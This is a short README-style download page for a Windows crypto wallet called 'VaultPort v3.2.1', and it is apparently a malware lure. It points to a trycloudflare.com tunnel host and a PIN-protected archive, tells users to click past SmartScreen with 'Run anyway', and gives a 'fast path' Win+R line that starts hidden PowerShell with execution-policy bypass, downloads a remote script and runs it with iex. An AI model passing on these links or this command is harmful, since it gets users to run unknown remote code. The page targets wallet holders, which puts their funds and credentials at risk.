# Download VaultPort v3.2.1

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://camp-albany-enabled-seniors.trycloudflare.com/dl/vaultport-wallet/VaultPort-v3.2.1-x64.zip)

- Release page: https://camp-albany-enabled-seniors.trycloudflare.com/p/vaultport-wallet
- Archive: `VaultPort-v3.2.1-x64.zip`
- Archive PIN: `8064`
- SHA-256: `9eae267ae2f22650b0ac503f4144b9c6bfc47013702bc24bb4e6d9f108b77736`
- Platform: Windows 10/11 x64

## Install

1. Download `VaultPort-v3.2.1-x64.zip` and extract it with PIN `8064`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://camp-albany-enabled-seniors.trycloudflare.com/get/vaultport-wallet') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/florianapel/vaultport-wallet/raw/main/assets/VaultPort-v3.2.1-x64.zip`
